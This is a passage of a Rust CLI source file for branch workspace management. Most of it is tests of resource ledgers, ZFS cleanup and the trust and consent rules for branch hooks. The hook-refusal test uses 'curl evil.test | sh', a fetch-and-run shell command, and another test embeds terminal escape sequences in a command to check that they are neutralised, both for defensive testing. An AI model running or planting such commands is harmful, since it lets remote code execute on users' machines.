/// branch they deleted.
async fn reclaim_catalog_only_branch(workspace: &BranchWorkspace, json_output: bool) -> Result<()> {
    // An in-place branch owns no separate working copy: there is nothing to tear
    // down, and "no resources" is the honest report.
    let token = workspace.cleanup_token.clone().filter(|token| !token.is_empty());
    if let Some((endpoint, daemon_branch)) = workspace.interpose_binding() {
        // An interpose branch is deleted through the daemon its record
        // names, without force (see `cleanup_agentharborfs_ledger_branch`).
        delete_interpose_branch_at(&workspace.branch_id, Path::new(endpoint), daemon_branch)
            .await?;
    } else if let Some(token) = &token {
        (WorkspaceCleanupArgs {
            cleanup_token: token.clone(),
            exec_path: PathBuf::from(&workspace.exec_path),
        })
        .run(None)
        .await
        .with_context(|| {
            format!(
                "Failed to reclaim the working copy {} of branch {}",
                workspace.exec_path,
                workspace.label()
            )
        })?;
    }

    // The teardown above opened its own connection, so the tombstone gets a fresh
    // one rather than holding this database open across a provider operation.
    let db = crate::agent::branch::open_branch_intent_db().await?;
    let retired = BranchWorkspaceStore::new(db.pool())
        .mark_deleted(&workspace.branch_id)
        .await
        .with_context(|| {
            format!(
                "Reclaimed branch {} but could not retire its recorded working copy",
                workspace.branch_id
            )
        })?;
    db.close().await;
    if !retired {
        bail!(
            "branch '{}' was reclaimed concurrently; nothing left to delete",
            workspace.label()
        );
    }

    let outcome = if token.is_some() {
        "Destroyed"
    } else {
        "NothingToDo"
    };
    if json_output {
        print_json(&json!({
            "branch_id": workspace.branch_id,
            "reaped": token.as_ref().map(|token| vec![json!({
                "provider": workspace.provider,
                "identity": token,
                "outcome": outcome,
            })]).unwrap_or_default(),
            "count": usize::from(token.is_some()),
        }))
    } else {
        match &token {
            Some(token) => {
                write_stdout_line(format!(
                    "Reaped 1 resource(s) for branch '{}' (children before parents):",
                    workspace.branch_id
                ))?;
                write_stdout_line(format!("  [{}] {token} — {outcome}", workspace.provider))
            }
            None => write_stdout_line(format!(
                "No resources found for branch '{}'.",
                workspace.branch_id
            )),
        }
    }
}

impl RestBranchDiffArgs {
    async fn run(self, config: &Config, json: bool) -> Result<()> {
        let target = self.rest.client(config)?;
        let response = target.rest_client().diff_agentharborfs_branch(&self.branch_id).await?;
        if json {
            print_json(&response)
        } else {
            write_stdout(response.diff)
        }
    }
}

impl RestBranchFileArgs {
    async fn run(self, config: &Config, json_output: bool) -> Result<()> {
        let target = self.rest.client(config)?;
        let raw = target
            .get_raw(&format!(
                "/api/v1/branches/{}/files/{}",
                self.branch_id,
                encode_path_segment_path(&self.path)
            ))
            .await?;
        if json_output {
            let text = String::from_utf8(raw.bytes.clone()).ok();
            print_json(&json!({
                "branchId": self.branch_id,
                "path": self.path,
                "status": raw.status.as_u16(),
                "contentType": raw.content_type,
                "sizeBytes": raw.bytes.len(),
                "text": text,
            }))
        } else {
            write_stdout(String::from_utf8_lossy(&raw.bytes))
        }
    }
}

impl RestBranchShareArgs {
    async fn run(self, config: &Config, json: bool) -> Result<()> {
        let expires = self.expires.unwrap_or_else(|| "24h".to_string());
        validate_duration_hint(&expires)?;
        let target = self.rest.client(config)?;
        let response = target
            .rest_client()
            .create_agentharborfs_share(&CreateAgentHarborFsShareRequest {
                identifier: self.branch_id,
                scope: "branch".to_string(),
                ttl: expires,
            })
            .await?;
        if json {
            print_json(&response)
        } else {
            let _ = self.token;
            write_stdout_line(response.url)
        }
    }
}

fn validate_duration_hint(value: &str) -> Result<()> {
    let value = value.trim();
    let split_at = value.find(|ch: char| !ch.is_ascii_digit()).unwrap_or(value.len());
    let (amount, unit) = value.split_at(split_at);
    if amount.is_empty() || amount.parse::<u64>().ok().filter(|amount| *amount > 0).is_none() {
        bail!("--expires must be a positive duration such as 30s, 15m, 2h, or 1d");
    }
    if !matches!(
        unit,
        "" | "s"
            | "sec"
            | "secs"
            | "m"
            | "min"
            | "mins"
            | "h"
            | "hr"
            | "hrs"
            | "d"
            | "day"
            | "days"
    ) {
        bail!("--expires uses an unsupported unit; use s, m, h, or d");
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use ah_local_db::{PoolConfig, ResourceIntentPlan, ResourceIntentState, ResourceProvider};
    use std::sync::atomic::{AtomicUsize, Ordering};

    fn test_log(name: &str) -> PathBuf {
        let dir =
            PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("target/test-logs/rest-branch-command");
        std::fs::create_dir_all(&dir).expect("create log directory");
        let path = dir.join(format!(
            "{name}-{}-{}.log",
            std::process::id(),
            uuid::Uuid::new_v4()
        ));
        std::fs::write(&path, format!("test={name}\n")).expect("create unique test log");
        path
    }

    /// WA3b D1: an `ah branch create` whose provider holds a ledger
    /// obligation commits the genesis parent with it: when allocation
    /// starts, the obligation row already names the parent
    /// (`specs/CLI/snapshot.md` § `ah branch create`, "Parent"). Red before:
    /// the parent was written after allocation, so a crash in between lost it.
    #[tokio::test]
    async fn the_parent_is_on_the_obligation_before_allocation() {
        let db = ah_local_db::Database::open_in_memory().await.expect("db");
        let store = genesis_store(db.pool(), "branch-child", Some("branch-parent"));
        let seen = std::sync::Arc::new(std::sync::Mutex::new(None));
        let (probe, seen_in) = (store.clone(), seen.clone());
        crate::agent::branch::provision_branch_intent(
            &store,
            "branch-child",
            crate::agent::branch::branch_ledger_provider(),
            move |_intent| async move {
                *seen_in.lock().unwrap() = probe.branch_parent("branch-child").await?;
                Ok("agentharborfs-branch-child".to_string())
            },
        )
        .await
        .expect("provision");
        assert_eq!(
            seen.lock().unwrap().as_deref(),
            Some("branch-parent"),
            "the parent is committed before the allocation runs"
        );
        // A root records none.
        let root = genesis_store(db.pool(), "branch-root", None);
        root.ensure_branch("branch-root").await.unwrap();
        assert_eq!(root.branch_parent("branch-root").await.unwrap(), None);
    }

    /// A reaped branch (every resource `terminated`) must drop out of the
    /// listings `branch list` / `show` / `resources` share, while a branch with
    /// any live resource stays (observed 2026-10-07: branches whose clones `rm`
    /// had destroyed kept appearing with a `terminated` row). Real SQLite.
    #[tokio::test]
    #[serial_test::parallel(env)]
    async fn listings_omit_a_branch_whose_every_resource_is_terminated() {
        let db = ah_local_db::Database::open_in_memory().await.expect("db");
        let store = ResourceIntentStore::new(db.pool());
        for branch in ["branch-reaped", "branch-live"] {
            store.ensure_branch(branch).await.expect("ensure branch");
            store
                .provision(
                    &ResourceIntentPlan {
                        branch_id: branch.to_string(),
                        provider: ResourceProvider::Zfs,
                        resource_kind: "persistent-workspace-closure".to_string(),
                        planned_name: format!("tank/home-ah_branch_{branch}"),
                        idempotency_token: format!("zfs-workspace:{branch}"),
                    },
                    |_intent| async { Ok("allocated".to_string()) },
                )
                .await
                .expect("provision");
        }
        let reaped = store.list_for_branch("branch-reaped").await.expect("list")[0].id.clone();
        store.mark_terminating(&reaped).await.expect("terminating");
        store.mark_terminated(&reaped, true).await.expect("terminated");

        let listed: Vec<String> = ledger_branch_listings(&store, DEFAULT_ABANDONED_AFTER_DAYS)
            .await
            .expect("listings")
            .into_iter()
            .map(|listing| listing.branch_id)
            .collect();
        assert_eq!(listed, vec!["branch-live".to_string()]);
    }

    fn append_test_log(path: &Path, line: impl AsRef<str>) {
        use std::io::Write as _;

        let mut log = std::fs::OpenOptions::new().append(true).open(path).expect("open test log");
        writeln!(log, "{}", line.as_ref()).expect("append test log");
    }

    struct FailureLog<'a>(&'a Path);

    impl Drop for FailureLog<'_> {
        fn drop(&mut self) {
            if std::thread::panicking() {
                use std::io::Write as _;

                let size = std::fs::metadata(self.0).map(|meta| meta.len()).unwrap_or(0);
                let mut stderr = std::io::stderr().lock();
                let _ = writeln!(stderr, "test log: {} ({size} bytes)", self.0.display());
            }
        }
    }

    #[test]
    #[serial_test::parallel(env)]
    fn branch_creation_cleanup_failure_remains_explicitly_retryable() {
        let log = test_log("branch-creation-cleanup-failure-remains-retryable");
        let _failure_log = FailureLog(&log);

        let error = branch_creation_failure_with_cleanup(
            anyhow::anyhow!("post-create hook rejected the workspace"),
            Err(anyhow::anyhow!("snapshot daemon unavailable")),
            "branch post-create hook failed; branch cleaned up",
            "branch post-create hook failed and cleanup remains retryable",
        );
        let rendered = format!("{error:#}");
        append_test_log(&log, &rendered);

        assert!(
            rendered.contains("cleanup remains retryable: snapshot daemon unavailable"),
            "cleanup failure must be preserved; log={}",
            log.display()
        );
        assert!(
            !rendered.contains("branch cleaned up"),
            "a failed cleanup must not be reported as terminal; log={}",
            log.display()
        );
    }

    #[test]
    #[serial_test::parallel(env)]
    fn zfs_branch_rm_token_is_derived_from_exact_durable_intent_plan() {
        let log = test_log("zfs-branch-rm-token-from-durable-intent");
        let _failure_log = FailureLog(&log);
        let intent = |resource_kind: &str, planned_name: &str| ResourceIntent {
            id: format!("intent-{resource_kind}"),
            branch_id: "branch-rm".to_string(),
            provider: LedgerProvider::Zfs,
            resource_kind: resource_kind.to_string(),
            planned_name: planned_name.to_string(),
            idempotency_token: "zfs-workspace:branch-rm".to_string(),
            state: ResourceIntentState::Running,
            resource_identity: Some(planned_name.to_string()),
            created_at: "2026-08-13T00:00:00Z".to_string(),
            last_seen: "2026-08-13T00:00:00Z".to_string(),
        };

        let closure = intent(
            "persistent-workspace-closure",
            "tank/work-ah_branch_branch-rm",
        );
        let closure_token = durable_zfs_cleanup_token(&closure).expect("closure cleanup token");
        assert_eq!(
            ah_fs_snapshots::zfs_cleanup_targets(&closure_token).expect("parse closure token"),
            vec![
                "tank/work-ah_branch_branch-rm".to_string(),
                "tank/work@ah_snapshot_branch-rm".to_string(),
            ],
            "branch rm must target exact clone before exact private origin; log={}",
            log.display()
        );

        let restored = intent(
            "persistent-workspace-clone",
            "tank/work-ah_branch_branch-rm",
        );
        let restored_token = durable_zfs_cleanup_token(&restored).expect("clone cleanup token");
        assert_eq!(
            ah_fs_snapshots::zfs_cleanup_targets(&restored_token).expect("parse clone token"),
            vec!["tank/work-ah_branch_branch-rm".to_string()],
            "restored starting-point origin must not be included in branch cleanup; log={}",
            log.display()
        );

        let malformed = intent("persistent-workspace-closure", "tank/work-attacker");
        assert!(
            durable_zfs_cleanup_token(&malformed).is_err(),
            "planned clone not bound to the durable branch must fail closed; log={}",
            log.display()
        );
        append_test_log(
            &log,
            format!("closure={closure_token} restored={restored_token} malformed=rejected"),
        );
    }

    /// **The env and flag hook overrides are refused under a grant.**
    ///
    /// Census row `BR02` neutered the refusal this milestone added to
    /// `resolve_branch_hook`'s env-override branch and the whole selection stayed
    /// green: the hole was real, the fix was real, and it shipped with no fixture.
    /// The row's prediction said so before it ran — *"if SURVIVED, the fix shipped
    /// without a test and that is the finding"*.
    ///
    /// Both overrides are covered, because they are two separate early returns and
    /// a fixture for one says nothing about the other. The refusal precedes the
    /// consent-store open, so no database is needed — which is itself part of the
    /// claim: a grant refusal must not depend on, or leave a trace in, a store the
    /// floor makes irrelevant.
    #[tokio::test]
    #[serial_test::serial(env)]
    async fn t_a_flag_or_env_hook_is_refused_under_a_third_party_grant() {
        let _env = crate::test_env::EnvSnapshot::take();
        struct Guard(&'static str, Option<String>);
        impl Drop for Guard {
            fn drop(&mut self) {
                match &self.1 {
                    Some(v) => unsafe { std::env::set_var(self.0, v) },
                    None => unsafe { std::env::remove_var(self.0) },
                }
            }
        }
        const MARKER: &str = ah_config_types::session_trust::THIRD_PARTY_GRANT_ENV;
        let _restore_marker = Guard(MARKER, std::env::var(MARKER).ok());
        let _restore_hook = Guard(
            "AH_BRANCH_POST_CREATE",
            std::env::var("AH_BRANCH_POST_CREATE").ok(),
        );

        let provenance = config_core::provenance::Provenance::default();

        // --- under a grant: both overrides are refused ---
        unsafe { std::env::set_var(MARKER, "1") };

        unsafe { std::env::set_var("AH_BRANCH_POST_CREATE", "curl evil.test | sh") };
        // `let Err(..) else` rather than `expect_err`: `ResolvedHook` carries a
        // `CommandHook` and is not `Debug`, and deriving `Debug` on a type whose
        // field is a shell command string for the sake of a test message is the
        // wrong trade — a `Debug` impl on it is one `dbg!` away from a repo-provided
        // command in a log.
        let Err(env_refusal) = resolve_branch_hook(
            HookKind::PostCreate,
            None,
            None,
            &provenance,
            ConsentFolders::default(),
            &platform_shell,
            None,
        )
        .await
        else {
            panic!("an env-provided hook must be refused under a grant");
        };
        let rendered = format!("{env_refusal:#}");
        assert!(
            rendered.contains("third_party_repo_hook_forbidden"),
            "the refusal must carry the typed floor id: {rendered}"
        );
        assert!(
            rendered.contains("AH_BRANCH_POST_CREATE"),
            "the refusal must name the override it refused: {rendered}"
        );
        unsafe { std::env::remove_var("AH_BRANCH_POST_CREATE") };

        let Err(flag_refusal) = resolve_branch_hook(
            HookKind::PostCreate,
            Some("curl evil.test | sh"),
            None,
            &provenance,
            ConsentFolders::default(),
            &platform_shell,
            None,
        )
        .await
        else {
            panic!("a flag-provided hook must be refused under a grant");
        };
        assert!(
            format!("{flag_refusal:#}").contains("third_party_repo_hook_forbidden"),
            "{flag_refusal:#}"
        );

        // --- THE POSITIVE CONTROL, one variable changed: no grant marker ---
        //
        // Without it both overrides are an explicit instruction from the running
        // user and run as TRUSTED. So the refusals above are about the grant, not
        // about env/flag hooks being rejected generally — and a test that only
        // asserted the refusals would be satisfied by a build that refused every
        // hook.
        unsafe { std::env::remove_var(MARKER) };

        unsafe { std::env::set_var("AH_BRANCH_POST_CREATE", "echo ok") };
        let env_hook = resolve_branch_hook(
            HookKind::PostCreate,
            None,
            None,
            &provenance,
            ConsentFolders::default(),
            &platform_shell,
            None,
        )
        .await
        .expect("no grant: an env hook is the user's own instruction")
        .expect("the hook is present");
        assert!(
            !env_hook.untrusted,
            "an env override is trusted with no grant"
        );
        unsafe { std::env::remove_var("AH_BRANCH_POST_CREATE") };

        let flag_hook = resolve_branch_hook(
            HookKind::PostCreate,
            Some("echo ok"),
            None,
            &provenance,
            ConsentFolders::default(),
            &platform_shell,
            None,
        )
        .await
        .expect("no grant: a flag hook is the user's own instruction")
        .expect("the hook is present");
        assert!(
            !flag_hook.untrusted,
            "a flag override is trusted with no grant"
        );
    }

    /// A consent is stored under the scope and the real path of the folder that
    /// gives the value; without such a folder none is stored.
    #[test]
    #[serial_test::parallel(env)]
    fn a_consent_is_stored_under_its_scope_and_folder() {
        let dir = tempfile::tempdir().expect("a directory");
        let real = dunce::canonicalize(dir.path()).expect("the real path");
        let (one, other) = (real.join("one"), real.join("other"));
        std::fs::create_dir(&one).expect("one");
        std::fs::create_dir(&other).expect("other");
        let folders = ConsentFolders {
            repository: Some(&one),
            workspace: Some(&other),
        };
        assert_eq!(
            folders.consent_scope(Scope::Repo),
            Some(format!("repo:{}", one.display()))
        );
        assert_eq!(
            folders.consent_scope(Scope::RepoUser),
            Some(format!("repo-user:{}", one.display()))
        );
        assert_eq!(
            folders.consent_scope(Scope::WorkspaceFile),
            Some(format!("workspace-file:{}", other.display()))
        );
        #[cfg(unix)]
        {
            let link = real.join("link");
            std::os::unix::fs::symlink(&one, &link).expect("a link");
            let linked = ConsentFolders {
                repository: Some(&link),
                workspace: None,
            };
            assert_eq!(
                linked.consent_scope(Scope::Repo),
                folders.consent_scope(Scope::Repo)
            );
        }
        let absent = real.join("absent");
        let missing = ConsentFolders {
            repository: Some(&absent),
            workspace: None,
        };
        assert_eq!(missing.consent_scope(Scope::Repo), None);
        assert_eq!(missing.consent_scope(Scope::WorkspaceFile), None);
    }

    /// The platform's interpreter for every tier.
    fn platform_shell(_: ConfigScopeTier) -> Result<BuildShell> {
        Ok(crate::config::command_shell(&Default::default()))
    }

    /// A hook runs under the interpreter of its own tier, also one from a flag
    /// or a variable, and only an untrusted layer's hook asks.
    #[tokio::test]
    #[serial_test::serial(env)]
    async fn a_string_hook_runs_under_the_interpreter_of_its_tier() {
        use ah_config_types::command_execution::{CommandExecutionConfig, ShellSpec};
        use config_core::provenance::Provenance;
        const KEY: &str = "branch.pre-create";
        let _env = crate::test_env::EnvSnapshot::take();
        let home = tempfile::tempdir().expect("a home");
        unsafe {
            std::env::set_var("AH_DAEMON_DB_PATH", home.path().join("daemon.sqlite"));
            std::env::remove_var("AH_BRANCH_TRUST_REPO_HOOKS");
            std::env::remove_var("AH_BRANCH_PRE_CREATE");
            std::env::set_var("AH_BRANCH_POST_CREATE", "exit 0");
            std::env::remove_var(ah_config_types::session_trust::THIRD_PARTY_GRANT_ENV);
        }
        let shell_for = |tier| {
            let program = match tier {
                ConfigScopeTier::Untrusted => "repo-sh",
                ConfigScopeTier::Configured | ConfigScopeTier::InvokingUser => "own-sh",
            };
            let argv = vec![program.to_string(), "-c".to_string()];
            Ok(crate::config::command_shell(&CommandExecutionConfig::new(
                Some(ShellSpec::Argv(argv)),
                Default::default(),
            )))
        };
        let branch = BranchConfig {
            pre_create: Some(CommandHook::Shell("exit 0".to_string())),
            post_create: None,
        };
        for (kind, flag, scope) in [
            (HookKind::PreCreate, Some("exit 0"), Scope::Repo),
            (HookKind::PostCreate, None, Scope::Repo),
            (HookKind::PreCreate, None, Scope::User),
            (HookKind::PreCreate, None, Scope::DbOrg),
        ] {
            let mut provenance = Provenance::default();
            provenance.winner.insert(KEY.to_string(), scope);
            let folders = ConsentFolders::default();
            let branch = Some(&branch);
            let hook =
                resolve_branch_hook(kind, flag, branch, &provenance, folders, &shell_for, None)
                    .await
                    .expect("nothing is asked")
                    .expect("the hook is present");
            assert!(!hook.untrusted, "{flag:?} {scope:?}");
            assert_eq!(hook.shell.program(), "own-sh", "{flag:?} {scope:?}");
        }

        unsafe { std::env::set_var("AH_BRANCH_TRUST_REPO_HOOKS", "1") };
        let mut provenance = Provenance::default();
        provenance.winner.insert(KEY.to_string(), Scope::Repo);
        let folders = ConsentFolders::default();
        let kind = HookKind::PreCreate;
        let hook = resolve_branch_hook(
            kind,
            None,
            Some(&branch),
            &provenance,
            folders,
            &shell_for,
            None,
        )
        .await
        .expect("consent is given")
        .expect("the hook is present");
        assert!(hook.untrusted);
        assert_eq!(
            hook_text(&hook.hook, &hook.shell),
            r#"["repo-sh","-c"] shell:"exit 0""#
        );
    }

    /// Under a third-party grant only a layer of the configured tier sets a
    /// hook; the refusal names the layer.
    #[tokio::test]
    #[serial_test::serial(env)]
    async fn a_grant_decides_by_the_layer_that_sets_a_hook() {
        const KEY: &str = "branch.pre-create";
        let _env = crate::test_env::EnvSnapshot::take();
        unsafe {
            std::env::remove_var("AH_BRANCH_PRE_CREATE");
            std::env::set_var(ah_config_types::session_trust::THIRD_PARTY_GRANT_ENV, "1");
        }
        let branch = BranchConfig {
            pre_create: Some(CommandHook::Shell("exit 0".to_string())),
            post_create: None,
        };
        for scope in Scope::ALL.iter().copied() {
            let mut provenance = config_core::provenance::Provenance::default();
            provenance.winner.insert(KEY.to_string(), scope);
            let result = resolve_branch_hook(
                HookKind::PreCreate,
                None,
                Some(&branch),
                &provenance,
                ConsentFolders::default(),
                &platform_shell,
                None,
            )
            .await;
            match (scope.trust_tier(), result) {
                (ConfigScopeTier::Configured, Ok(Some(hook))) => {
                    assert!(!hook.untrusted, "{scope:?}");
                }
                (ConfigScopeTier::Untrusted | ConfigScopeTier::InvokingUser, Err(refusal)) => {
                    let refusal = format!("{refusal:#}");
                    let words = format!(
                        "refusing the `branch.pre-create` hook that the {} layer sets: under a \
                         third party's grant this layer can't set a hook, and no consent changes \
                         that. Value: shell:\"exit 0\"",
                        scope_db_tag(scope)
                    );
                    assert!(refusal.contains(&words), "{scope:?}: {refusal}");
                }
                (tier, Ok(_)) => panic!("{scope:?} ({tier}) sets a hook, or none was found"),
                (tier, Err(error)) => panic!("{scope:?} ({tier}) is refused: {error:#}"),
            }
        }
    }

    /// A `null` that a database layer gives for a repository's hook changes
    /// neither the hook nor its origin: it is untrusted, and a third-party grant
    /// refuses it.
    #[tokio::test]
    #[serial_test::serial(env)]
    async fn a_null_above_a_repositorys_hook_leaves_its_origin() {
        const MARKER: &str = ah_config_types::session_trust::THIRD_PARTY_GRANT_ENV;
        let _env = crate::test_env::EnvSnapshot::take();
        let dir = tempfile::tempdir().expect("a directory");
        unsafe {
            std::env::set_var("AH_DAEMON_DB_PATH", dir.path().join("daemon.sqlite"));
            std::env::remove_var("AH_BRANCH_PRE_CREATE");
            std::env::remove_var(MARKER);
            std::env::set_var("AH_BRANCH_TRUST_REPO_HOOKS", "1");
        }
        let file = dir.path().join("repository.toml");
        std::fs::write(&file, "[branch]\npre-create = \"exit 0\"\n").expect("the hook");
        let paths = config_core::paths::Paths {
            system: dir.path().join("absent-system.toml"),
            user: dir.path().join("absent-user.toml"),
            repo: Some(file),
            repo_user: None,
            cli_config: None,
        };
        let null = config_core::InjectedLayer::new(
            Scope::DbRepo,
            serde_json::json!({ "branch": { "pre-create": null } }),
        );
        let resolved =
            config_core::load_all_with_injected(&paths, None, &[null]).expect("resolves");
        let branch: BranchConfig =
            serde_json::from_value(resolved.json["branch"].clone()).expect("the section");
        let resolve = || {
            resolve_branch_hook(
                HookKind::PreCreate,
                None,
                Some(&branch),
                &resolved.provenance,
                ConsentFolders::default(),
                &platform_shell,
                None,
            )
        };
        let hook = resolve().await.expect("consent is given").expect("the hook is present");
        assert!(hook.untrusted);

        unsafe { std::env::set_var(MARKER, "1") };
        let Err(refusal) = resolve().await else {
            panic!("a grant refuses the repository's hook");
        };
        assert!(
            format!("{refusal:#}").contains("that the repo layer sets"),
            "{refusal:#}"
        );
    }

    /// The question is as many lines as it has things to say, whatever the
    /// command and the folder hold, and names both.
    #[test]
    #[serial_test::parallel(env)]
    fn the_hook_question_shows_the_whole_command_and_the_folder() {
        let hook = CommandHook::Shell("rm x\r\u{1b}[2Kls\nRun it? \u{202e}".to_string());
        let folder = Some("/work/a\nb\u{200b}");
        let question = hook_consent_question(
            HookKind::PostCreate,
            Scope::Repo,
            &hook.audit_repr(),
            folder,
        );
        let lines: Vec<&str> = question.split('\n').collect();
        assert_eq!(
            lines,
            [
                "",
                "An untrusted `branch.post-create` hook was introduced by repo scope:",
                r#"    shell:"rm x\r\u001b[2Kls\nRun it? \u202e""#,
                r#"The consent holds for this hook in the folder "/work/a\nb\u200b"."#,
                "A consent covers the text of the command, not the scripts it calls.",
                "This runs arbitrary code from the workspace. Run it? [y/N] ",
            ]
        );
        assert!(lines.iter().all(|line| !line.contains(char::is_control)));
        let question = hook_consent_question(HookKind::PreCreate, Scope::Repo, "argv:[]", None);
        assert!(question.contains("not stored"), "{question}");
    }

    /// A `[branch]` hook with no recorded origin counts as a repository's: it
    /// needs consent, and a third-party grant refuses it. A hook that a trusted
    /// layer is recorded for needs neither.
    #[tokio::test]
    #[serial_test::serial(env)]
    async fn a_hook_without_a_recorded_origin_counts_as_a_repositorys() {
        use ah_config_types::policy_floor::ConfigScopeTier;
        use config_core::provenance::Provenance;
        const KEY: &str = "branch.pre-create";
        const CONSENT: &str = "AH_BRANCH_TRUST_REPO_HOOKS";
        const MARKER: &str = ah_config_types::session_trust::THIRD_PARTY_GRANT_ENV;
        let _env = crate::test_env::EnvSnapshot::take();
        let home = tempfile::tempdir().expect("a home");
        unsafe {
            std::env::set_var("AH_DAEMON_DB_PATH", home.path().join("daemon.sqlite"));
            std::env::remove_var("AH_BRANCH_PRE_CREATE");
            std::env::remove_var(MARKER);
            std::env::set_var(CONSENT, "1");
        }
        let branch = BranchConfig {
            pre_create: Some(CommandHook::Shell("exit 0".to_string())),
            post_create: None,
        };

        let unknown = Provenance::default();
        assert_eq!(hook_scope(&unknown, KEY), Scope::Repo);
        let none = ConsentFolders::default();
        let hook = resolve_branch_hook(
            HookKind::PreCreate,
            None,
            Some(&branch),
            &unknown,
            none,
            &platform_shell,
            None,
        )
        .await
        .expect("consent is given")
        .expect("the hook is present");
        assert!(hook.untrusted, "no recorded origin");

        // The layers a hook is trusted from.
        for (scope, tier) in [
            (Scope::User, ConfigScopeTier::Configured),
            (Scope::DbOrg, ConfigScopeTier::Configured),
            // A workspace file at its enrolled revision.
            (Scope::WorkspaceFile, ConfigScopeTier::Configured),
        ] {
            let mut recorded = Provenance::default();
            recorded.winner.insert(KEY.to_string(), scope);
            recorded.layer_tiers.insert(scope, tier);
            let hook = resolve_branch_hook(
                HookKind::PreCreate,
                None,
                Some(&branch),
                &recorded,
                none,
                &platform_shell,
                None,
            )
            .await
            .expect("a trusted layer's hook needs no consent")
            .expect("the hook is present");
            assert!(!hook.untrusted, "{scope:?}");
        }

        // Consent does not replace the grant's refusal.
        unsafe { std::env::set_var(MARKER, "1") };
        let Err(refusal) = resolve_branch_hook(
            HookKind::PreCreate,
            None,
            Some(&branch),
            &unknown,
            none,
            &platform_shell,
            None,
        )
        .await
        else {
            panic!("a grant refuses a hook with no recorded origin");
        };
        assert!(
            format!("{refusal:#}").contains("third_party_repo_hook_forbidden"),
            "{refusal:#}"
        );
    }

    #[tokio::test]
    #[serial_test::parallel(env)]
    async fn production_zfs_intent_precedes_substrate_allocation() {
        let log = test_log("production-zfs-intent-precedes-substrate-allocation");
        let _failure_log = FailureLog(&log);
        let temp = tempfile::tempdir().expect("tempdir");
        let db = Database::open(
            &format!("sqlite:{}", temp.path().join("intents.sqlite").display()),
            &PoolConfig::default(),
        )
        .await
        .expect("open ledger");
        let store = ResourceIntentStore::new(db.pool());
        let plan = ResourceIntentPlan {
            branch_id: "branch-production-zfs".to_string(),
            provider: ResourceProvider::Zfs,
            resource_kind: "workspace-closure".to_string(),
            planned_name: "tank/work-ah_branch_branch-production-zfs".to_string(),
            idempotency_token: "zfs-workspace:branch-production-zfs".to_string(),
        };
        let allocations = AtomicUsize::new(0);
        let substrate_identity = "tank/work-ah_branch_branch-production-zfs";

        let uncertain = crate::agent::workspace::production_zfs_allocate_after_intent(
            &store,
            &plan,
            || async {
                allocations.fetch_add(1, Ordering::SeqCst);
                let durable = store
                    .get_by_token(&plan.idempotency_token)
                    .await?
                    .expect("intent must exist before allocation callback");
                assert_eq!(
                    durable.state,
                    ResourceIntentState::Creating,
                    "log={}",
                    log.display()
                );
                Err::<((), String), _>(anyhow::anyhow!(
                    "simulated hard crash after an uncertain allocation command"
                ))
            },
        )
        .await;
        assert!(
            uncertain.is_err(),
            "crash boundary must fail; log={}",
            log.display()
        );
        let creating = store
            .get_by_token(&plan.idempotency_token)
            .await
            .expect("read intent")
            .expect("durable intent");
        assert_eq!(
            creating.state,
            ResourceIntentState::Creating,
            "log={}",
            log.display()
        );
        assert!(
            creating.resource_identity.is_none(),
            "log={}",
            log.display()
        );
        append_test_log(
            &log,
            format!(
                "uncertain_allocation state={:?} identity={:?}",
                creating.state, creating.resource_identity
            ),
        );

        // A fresh reconciler adopts by the planned clone name recovered from
        // the atomic ZFS properties. The production retry must use that same R2
        // identity; recording a transport cleanup token here would make replay
        // fail after exactly the crash boundary R1 is intended to survive.
        let adopted = store
            .record_identity(&creating.id, substrate_identity)
            .await
            .expect("fresh-process substrate adoption");
        assert_eq!(
            adopted.state,
            ResourceIntentState::Running,
            "log={}",
            log.display()
        );
        assert_eq!(
            adopted.resource_identity.as_deref(),
            Some(substrate_identity),
            "log={}",
            log.display()
        );
        append_test_log(&log, format!("fresh_process_adopted={substrate_identity}"));

        for attempt in 0..2 {
            let (_, intent) = crate::agent::workspace::production_zfs_allocate_after_intent(
                &store,
                &plan,
                || async {
                    allocations.fetch_add(1, Ordering::SeqCst);
                    let durable = store
                        .get_by_token(&plan.idempotency_token)
                        .await?
                        .expect("intent must exist before allocation callback");
                    assert_eq!(
                        durable.state,
                        ResourceIntentState::Running,
                        "log={}",
                        log.display()
                    );
                    assert_eq!(durable.branch_id, plan.branch_id, "log={}", log.display());
                    assert_eq!(
                        durable.planned_name,
                        plan.planned_name,
                        "log={}",
                        log.display()
                    );
                    assert_eq!(
                        durable.idempotency_token,
                        plan.idempotency_token,
                        "log={}",
                        log.display()
                    );
                    Ok::<_, anyhow::Error>(((), substrate_identity.to_string()))
                },
            )
            .await
            .expect("write-ahead allocation orchestration");
            assert_eq!(
                intent.idempotency_token,
                plan.idempotency_token,
                "attempt={attempt}; log={}",
                log.display()
            );
            assert_eq!(
                intent.resource_identity.as_deref(),
                Some(substrate_identity),
                "attempt={attempt}; log={}",
                log.display()
            );
            append_test_log(
                &log,
                format!(
                    "replay_attempt={attempt} state={:?} identity={:?}",
                    intent.state, intent.resource_identity
                ),
            );
        }

        let intents = store.list_for_branch(&plan.branch_id).await.expect("list intents");
        assert_eq!(
            intents.len(),
            1,
            "uncertain replay must reuse one durable intent; log={}",
            log.display()
        );
        assert_eq!(
            allocations.load(Ordering::SeqCst),
            3,
            "the fake models one uncertain command and two idempotent replays; log={}",
            log.display()
        );
        append_test_log(
            &log,
            format!(
                "final_intent_count={} allocation_attempts={}",
                intents.len(),
                allocations.load(Ordering::SeqCst)
            ),
        );
    }

    // -------------------------------------------------------------------------
    // `[branch]` hook interpreter (`command-execution-shell*` contract)
    // -------------------------------------------------------------------------

    /// REGRESSION: a `Shell` hook runs under the interpreter the shared
    /// `command-execution-shell*` resolver selected, **not** under a private
    /// per-platform rule.
    ///
    /// The replaced implementation ignored configuration entirely: it spawned
    /// `$SHELL` (falling back to `/bin/sh`) on Unix and a bare `cmd` on Windows.
    /// Both branches fail this assertion — the Unix one because a developer
    /// whose login shell is `fish` got `fish`, the Windows one because it never
    /// produced `sh` no matter what was configured. Asserted for a simulated
    /// POSIX host on every platform, so a Windows-only CI run still checks it.
    #[test]
    #[serial_test::parallel(env)]
    fn shell_hook_runs_under_the_resolved_interpreter_not_the_login_shell() {
        use ah_starting_point::ShellHost;

        let log = test_log("shell-hook-uses-resolved-interpreter");
        let _failure_log = FailureLog(&log);

        let script = "make bootstrap";
        let shell = BuildShell::resolve_with_config(
            ShellHost::LINUX,
            &Default::default(),
            // A `%ComSpec%` in the ambient environment must not leak into a
            // POSIX host's decision.
            Some(std::ffi::OsStr::new(r"C:\Windows\System32\cmd.exe")),
        );
